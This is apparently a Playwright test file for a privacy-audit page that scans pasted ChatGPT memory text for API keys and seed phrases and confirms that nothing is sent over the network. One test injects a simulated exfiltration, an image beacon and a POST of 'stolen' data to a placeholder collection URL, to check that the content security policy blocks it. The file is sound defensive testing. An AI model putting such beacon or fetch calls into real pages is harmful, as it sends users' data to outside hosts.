import { readFile } from 'node:fs/promises';
import { expect, test } from '@playwright/test';
import { expectNothingSent, open, phrase, watch } from './support';

// An obviously fake key, assembled here so no key-shaped string is committed.
const FAKE_KEY = ['sk', 'proj', `FAKE${'zQ4wE8rT2yU6'.repeat(4)}`].join('-');
const ANSWER = [
  '# Work',
  '- Builds a side project on the OpenAI API [saved 2025-05-01]',
  `- Keeps its config at hand: OPENAI_API_KEY=${FAKE_KEY} [saved 2025-05-02]`,
  'Total: 2',
].join('\n');

test("/audit/ reads Sam's file without a single request", async ({ page }) => {
  const watcher = await watch(page);
  await open(page, '/audit/');
  await expect(page.getByTestId('meter-state')).toHaveText('Counting since the page finished loading.');
  await expect(page.getByTestId('input')).toHaveAttribute('spellcheck', 'false');

  // Copying the prompt says so. The page may write the clipboard but never read it, so the text isn't read back.
  await page.context().grantPermissions(['clipboard-write']);
  const copy = page.locator('#prompt button.copy');
  await copy.click();
  await expect(copy).toHaveAttribute('data-state', 'done');
  await expect(copy.locator('.copy-done')).toBeVisible();

  watcher.start();
  await page.getByTestId('demo').click();
  await expect(page.getByTestId('roast')).toHaveCount(4);
  // Focus follows the result, so a keyboard or screen reader lands on it.
  await expect(page.locator('section[aria-labelledby="keeps-title"]')).toBeFocused();
  await expect(page.getByTestId('roast').first()).toContainText('ChatGPT keeps 19 facts on you');
  await expect(page.getByTestId('fact')).toHaveCount(19 + 6 + 8 + 6);
  await expect(page.getByTestId('score')).toHaveText(['19', '6', '8', '6']);
  await expect(page.getByTestId('score-total')).toHaveText('39');
  await expect(page.getByTestId('kept')).toHaveText('39');

  // A dropped fact leaves the copy.
  await page.getByTestId('fact').first().getByRole('checkbox').uncheck();
  await expect(page.getByTestId('kept')).toHaveText('38');

  await expectNothingSent(page, watcher);
});

test('/audit/ masks a key inside an answer, on the page and in the copy', async ({ page }) => {
  const watcher = await watch(page);
  await open(page, '/audit/');

  watcher.start();
  await page.getByTestId('input').fill(ANSWER);
  await page.getByTestId('scan').click();
  await expect(page.locator('[data-testid=result][data-mode=chatgpt]').getByTestId('fact')).toHaveCount(2);
  const finding = page.getByTestId('finding');
  await expect(finding).toHaveCount(1);
  await expect(finding).toHaveAttribute('data-type', 'openai');
  await expect(finding.getByTestId('finding-preview')).toContainText('…');

  const shown = (await page.locator('main').allInnerTexts()).join('\n');
  expect(shown).not.toContain(FAKE_KEY);
  expect(shown).not.toContain(FAKE_KEY.slice(12, 28));

  const [download] = await Promise.all([
    page.waitForEvent('download'),
    page.getByRole('button', { name: 'Download .md' }).click(),
  ]);
  // The button says the file was saved, for the eye and for a screen reader.
  await expect(page.locator('button.copy', { hasText: 'Download .md' })).toHaveAttribute(
    'data-state',
    'done',
  );
  await expect(page.getByRole('status').filter({ hasText: /\.md saved to your device/ })).toHaveCount(1);
  const file = await readFile(await download.path(), 'utf8');
  expect(file).toContain('Builds a side project on the OpenAI API');
  expect(file).not.toContain(FAKE_KEY.slice(12, 28));

  await expectNothingSent(page, watcher);
});

test('/audit/ draws the keys in an answer a hundred at a time and counts them all', async ({ page }) => {
  const watcher = await watch(page);
  await open(page, '/audit/');
  watcher.start();
  // 250 wallets, a phrase a line, built here: no phrase sits in the source.
  const list = Array.from({ length: 250 }, (_, n) => phrase(100 + n));
  await page.getByTestId('input').fill(list.map((words) => words.join(' ')).join('\n'));
  await page.getByTestId('scan').click();
  const cards = page.getByTestId('finding');
  const more = page.getByTestId('audit-more');
  await expect(page.locator('.file-keys-head')).toContainText('250 keys were inside these answers');
  await expect(cards).toHaveCount(100);
  await expect(more).toHaveText('Show 100 more keys');
  await more.click();
  await expect(cards).toHaveCount(200);
  await expect(cards.nth(100)).toBeFocused();
  await expect(more).toHaveText('Show all 250 keys');
  await more.click();
  await expect(cards).toHaveCount(250);
  await expect(more).toHaveCount(0);
  await expectNothingSent(page, watcher);
});

test('the meter counts an attempt to send data, and the policy refuses it', async ({ page }) => {
  const watcher = await watch(page);
  await open(page, '/audit/');
  await page.getByTestId('demo').click();
  await expect(page.getByTestId('roast')).toHaveCount(4);

  const outcome = await page.evaluate(async () => {
    const image = new Image();
    image.src = 'https://example.com/pixel.gif';
    document.body.append(image);
    try {
      await fetch('https://example.com/collect', { method: 'POST', body: 'stolen' });
      return 'sent';
    } catch {
      return 'refused';
    }
  });
  expect(outcome).toBe('refused');
  // Both attempts count as requests (the image through resource timing), and both count as blocked.
  await expect(page.getByTestId('meter-requests')).toHaveText('2');
  await expect(page.getByTestId('meter-bytes')).toHaveText('6');
  await expect(page.getByTestId('meter-blocked')).toHaveText('2');
  await expect(page.getByTestId('meter-entries')).toContainText(
    'Tried fetch to https://example.com/collect (6 bytes)',
  );
  const violations = await watcher.violations();
  expect(violations.map((line) => line.split(' ')[0]).sort()).toEqual(['connect-src', 'img-src']);
});
